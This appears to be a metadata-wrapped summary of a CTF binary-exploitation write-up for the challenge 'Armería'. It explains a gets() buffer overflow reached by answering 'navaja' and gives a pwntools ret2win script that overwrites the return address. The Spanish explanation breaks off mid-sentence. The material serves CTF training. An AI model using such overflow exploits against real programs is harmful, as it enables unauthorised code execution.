# Armería

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-41D00CB83D515185`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: pwn/Armería/solver/writeup.md
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/Armería/solver/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Entre tantas armas blancas hay una que siempre destaco como mi favorita… ¿Sabrás adivinar cuál es?

## Concept

Entre tantas armas blancas hay una que siempre destaco como mi favorita… ¿Sabrás adivinar cuál es?

## Objective

Reproduce the documented solution for Armería and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Archivos
- Resolución

## Tools

python, pwntools, gdb

## Phases

### analysis: Archivos

Armería

**Expected:** Binario ELF

### exploitation: Resolución

En primer lugar, al decompilar el binario, encontramos una función main: Dentro de main podemos observar una llamada interesante a una función vuln() que solo es accesible si nuestra respuesta a la pregunta que se nos plantea es navaja o Navaja. Al analizar vuln(), notamos el uso de la función gets(), conocida por ser insegura. Esta función no valida el tamaño del buffer de destino y acepta todo el flujo de entrada estándar stdin, lo que abre la puerta a posibles desbordamientos de buffer. Si co

```python
from pwn import *  

context.binary = './Armeria'  
elf = context.binary  
p = process(elf.path)  
  
offset = 72  
win_addr = p64(0x401262)  
ret = p64(0x401016)
payload = b"A" * offset + ret + win_addr  
  
p.sendline(b"navaja")  
p.sendlineafter("es tu modelo favorito de navaja?",payload)  
output = p.recvall(timeout=1)  
print("OUTPUT DEL BINARIO:")  
print(output.decode(errors="ignore"))  
p.interactive()
```

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `pwn/Armería/solver/writeup.md`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/Armería/solver/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
